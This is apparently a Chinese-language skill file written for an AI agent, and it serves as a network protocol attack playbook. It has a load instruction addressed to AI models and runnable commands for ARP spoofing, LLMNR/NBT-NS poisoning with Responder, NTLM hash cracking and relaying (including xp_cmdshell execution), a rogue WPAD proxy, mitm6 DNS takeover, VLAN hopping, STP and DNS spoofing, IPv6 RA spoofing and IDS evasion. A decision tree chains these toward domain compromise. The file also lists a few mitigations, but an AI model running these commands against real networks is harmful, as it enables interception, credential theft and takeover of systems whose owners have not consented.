---
name: network-protocol-attacks
description: >-
  网络协议攻击手册。当利用二层/三层协议时使用，包括 ARP 欺骗、LLMNR/NBT-NS/mDNS 投毒、WPAD 滥用、DHCPv6 攻击、VLAN 跳跃、STP 操纵、DNS 欺骗、IPv6 攻击以及 IDS/IPS 规避。
---

# SKILL: 网络协议攻击 — 专家攻击手册

> **AI LOAD INSTRUCTION**: 专家级网络协议攻击技术。涵盖 ARP 欺骗、名称解析投毒（LLMNR/NBT-NS/mDNS）、WPAD 滥用、DHCPv6 接管、VLAN 跳跃、STP 操纵、DNS 欺骗、IPv6 攻击以及 IDS/IPS 规避。基础模型常常忽略这些攻击之间的串联机会以及现代交换网络利用的细微之处。

## 0. 相关路由

深入之前，考虑加载：

- [tunneling-and-pivoting](../tunneling-and-pivoting/SKILL.md)：在建立 MitM 位置后进行流量重定向
- [ntlm-relay-coercion](../ntlm-relay-coercion/SKILL.md)：中继来自投毒攻击捕获的 NTLM 哈希
- [unauthorized-access-common-services](../unauthorized-access-common-services/SKILL.md)：利用网络攻击期间发现的服务
- [traffic-analysis-pcap](../traffic-analysis-pcap/SKILL.md)：分析来自 MitM 的捕获流量

### 进阶参考

当需要以下内容时，也请加载 [NAME_RESOLUTION_POISONING.md](./NAME_RESOLUTION_POISONING.md)：
- 详细的 Responder/mitm6 配置与工作流
- NTLM 中继目标选择与串联
- 凭据格式分析与破解优先级

---

## 1. ARP 欺骗

### 免费 ARP — MitM 定位

```bash
# arpspoof (dsniff suite)
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP &
arpspoof -i eth0 -t GATEWAY_IP VICTIM_IP &

# ettercap — ARP poisoning with sniffing
ettercap -T -q -i eth0 -M arp:remote /VICTIM_IP// /GATEWAY_IP//

# bettercap — modern framework
bettercap -iface eth0
> set arp.spoof.targets VICTIM_IP
> arp.spoof on
> net.sniff on
```

### 选择性目标

```bash
# bettercap — target specific hosts, avoid detection
> set arp.spoof.targets 10.0.0.50,10.0.0.51
> set arp.spoof.fullduplex true
> set arp.spoof.internal true
> arp.spoof on
```

### 检测指标

- ARP 表中出现重复的 MAC 地址
- 来自非网关 IP 的免费 ARP 风暴
- 工具：`arpwatch`、静态 ARP 条目、802.1X 端口认证

---

## 2. LLMNR / NBT-NS / mDNS 投毒

### Responder — 凭据捕获

```bash
# Basic poisoning (LLMNR + NBT-NS + mDNS)
responder -I eth0 -dwPv

# Key flags:
# -d  Enable answers for DHCP broadcast requests (fingerprinting)
# -w  Start WPAD rogue proxy
# -P  Force NTLM auth for WPAD
# -v  Verbose

# Analyze mode only (passive, no poisoning)
responder -I eth0 -A
```

### 捕获的哈希格式

| 协议 | 哈希类型 | Hashcat 模式 | 可破解性 |
|---|---|---|---|
| NTLMv1 | NetNTLMv1 | 5500 | 快 — 彩虹表可行 |
| NTLMv2 | NetNTLMv2 | 5600 | 中等 — 字典 + 规则 |
| NTLMv1-ESS | NetNTLMv1 | 5500 | 快 — 同 NTLMv1 |

```bash
# Crack captured hashes
hashcat -m 5600 hashes.txt wordlist.txt -r rules/best64.rule
john --format=netntlmv2 hashes.txt --wordlist=wordlist.txt
```

### 用中继替代破解

```bash
# ntlmrelayx — relay captured NTLM to other services
ntlmrelayx.py -tf targets.txt -smb2support
ntlmrelayx.py -t ldaps://DC01 --delegate-access    # RBCD attack
ntlmrelayx.py -t mssql://DB01 -q "exec xp_cmdshell 'whoami'"
```

---

## 3. WPAD 滥用

```bash
# Responder with WPAD proxy
responder -I eth0 -wPv

# WPAD flow:
# 1. Client queries DHCP for WPAD → DNS for wpad.domain.com → LLMNR/NBT-NS
# 2. Responder answers with rogue wpad.dat
# 3. Browser uses attacker's proxy → forced NTLM auth → credential capture
```

### 手动编写 WPAD PAC 文件

```javascript
// Rogue wpad.dat content
function FindProxyForURL(url, host) {
    return "PROXY ATTACKER_IP:3128; DIRECT";
}
```

---

## 4. DHCPv6 攻击 — mitm6

即使在纯 IPv4 网络中，Windows 客户端默认也会发送 DHCPv6 请求（solicitation）。

```bash
# mitm6 → DNS takeover → NTLM relay
mitm6 -d domain.com

# In parallel: relay captured NTLM to LDAP(S) for delegation
ntlmrelayx.py -6 -t ldaps://DC01 -wh fakewpad.domain.com -l loot --delegate-access

# Attack chain:
# 1. mitm6 answers DHCPv6 → sets attacker as IPv6 DNS
# 2. Victim DNS queries go to attacker → WPAD redirect
# 3. Forced NTLM auth → relay to LDAP → create machine account or RBCD
```

### 关键条件

- 目标禁用 SMB 签名（用于 SMB 中继）
- DC 未强制 LDAP 签名（用于 LDAP 中继）
- Domain Computers 配额 > 0（用于创建机器账户，默认：10）

---

## 5. VLAN 跳跃

### 交换机欺骗（DTP）

```bash
# yersinia — DTP attack to negotiate trunk
yersinia dtp -attack 1 -interface eth0

# frogger.sh — automated VLAN hopping via DTP
./frogger.sh
# Sends DTP frames → switch enables trunking → access all VLANs

# After trunk established:
modprobe 8021q
vconfig add eth0 TARGET_VLAN
ifconfig eth0.TARGET_VLAN 10.10.10.1 netmask 255.255.255.0 up
```

### 双重标记（802.1Q）

```bash
# Craft double-tagged frame: outer=native VLAN, inner=target VLAN
# scapy:
from scapy.all import *
pkt = Ether()/Dot1Q(vlan=1)/Dot1Q(vlan=100)/IP(dst="TARGET")/ICMP()
sendp(pkt, iface="eth0")

# Limitation: one-way only (responses go to real gateway)
# Effective for blind attacks (e.g., targeting a server)
```

### 缓解措施

- 禁用 DTP：`switchport nonegotiate`
- 将 native VLAN 设为未使用：`switchport trunk native vlan 999`
- 裁剪 VLAN：仅在 trunk 端口允许所需的 VLAN

---

## 6. STP 操纵

### 抢占根桥

```bash
# yersinia — claim root bridge with lowest priority
yersinia stp -attack 4 -interface eth0

# Send BPDUs with priority 0 → become root bridge
# All traffic flows through attacker → MitM
```

### 拓扑变更攻击

```bash
# Send TC (Topology Change) BPDUs → force MAC table flush
yersinia stp -attack 1 -interface eth0
# Switches flood all ports temporarily → sniff traffic
```

### 缓解措施

- 在接入端口启用 BPDU Guard
- 在指定端口启用 Root Guard
- `spanning-tree portfast bpduguard enable`

---

## 7. DNS 欺骗

### DNS 缓存投毒

```bash
# bettercap DNS spoofing
bettercap -iface eth0
> set dns.spoof.domains target.com, *.target.com
> set dns.spoof.address ATTACKER_IP
> dns.spoof on

# ettercap DNS spoofing (via etter.dns config)
echo "target.com A ATTACKER_IP" >> /etc/ettercap/etter.dns
ettercap -T -q -i eth0 -P dns_spoof -M arp:remote /VICTIM// /GATEWAY//
```

### Kaminsky 攻击变种

对递归解析器进行洪泛，针对随机子域发送伪造响应，每个响应都包含恶意的 authority 段，将 NS 记录指向攻击者控制的服务器。

---

## 8. IPv6 攻击

### 路由器通告（RA）欺骗

```bash
# Send rogue RA → victim configures attacker as default gateway
atk6-fake_router6 eth0 ATTACKER_IPV6_PREFIX/64

# THC-IPv6 suite for comprehensive IPv6 attacks
atk6-parasite6 eth0     # ICMPv6 neighbor spoofing
atk6-redir6 eth0 ...    # Traffic redirection via ICMPv6 redirect
```

### SLAAC 滥用

```bash
# Advertise rogue prefix → victim auto-configures IPv6 address
# Combined with rogue DNS (RA option) → full MitM over IPv6
# Windows prioritizes IPv6 over IPv4 by default
```

---

## 9. IDS/IPS 规避

| 技术 | 方法 | 工具/标志 |
|---|---|---|
| IP 分片 | 将 payload 拆分到多个分片 | `nmap -f`, `fragroute` |
| TTL 操纵 | 设置 TTL 使其在 IDS 处过期但能到达目标 | `fragroute` |
| 编码规避 | URL/Unicode/十六进制编码 | 手动、自定义脚本 |
| 会话拼接 | 将 TCP payload 拆分到多个分段 | `fragroute`, `nmap --data-length` |
| 基于时序 | 慢速扫描以规避基于速率的检测 | `nmap -T0`, `nmap -T1` |
| 诱饵扫描 | 将真实扫描与诱饵源 IP 混合 | `nmap -D RND:10` |
| Idle/Zombie 扫描 | 使用空闲主机作为扫描代理 | `nmap -sI ZOMBIE_IP` |

```bash
# fragroute — fragment and reorder packets
echo "ip_frag 8" > /tmp/frag.conf
echo "order random" >> /tmp/frag.conf
fragroute -f /tmp/frag.conf TARGET_IP

# nmap evasion combinations
nmap -sS -f --mtu 24 --data-length 50 -D RND:5 -T2 TARGET
```

---

## 10. 决策树

```
Network access obtained — want to escalate via network attacks
│
├── On same broadcast domain as targets?
│   ├── YES → ARP spoof for MitM (§1)
│   │   └── Capture plaintext creds or redirect traffic
│   └── NO → need VLAN hopping first (§5)
│       ├── DTP enabled? → switch spoofing
│       └── Know native VLAN? → double tagging
│
├── Windows environment?
│   ├── LLMNR/NBT-NS enabled? (default YES)
│   │   └── Run Responder (§2) → capture NetNTLM hashes
│   │       ├── NTLMv1? → crack fast or relay
│   │       └── NTLMv2? → relay (§2) or crack with rules
│   │
│   ├── WPAD configured or auto-detect? → WPAD abuse (§3)
│   │
│   └── IPv6 not hardened? (default) → mitm6 + ntlmrelayx (§4)
│       └── LDAP relay → RBCD → domain compromise
│
├── Need DNS control?
│   ├── MitM already established? → DNS spoofing (§7)
│   └── DHCPv6 available? → mitm6 for DNS takeover (§4)
│
├── Managed switches with weak config?
│   ├── BPDU Guard off? → STP root bridge claim (§6)
│   └── DTP enabled? → VLAN hopping (§5)
│
├── IPv6 attack surface?
│   └── RA spoofing / SLAAC abuse (§8) → MitM over IPv6
│
└── IDS/IPS in path?
    └── Apply evasion techniques (§9) — fragmentation, timing, encoding
```
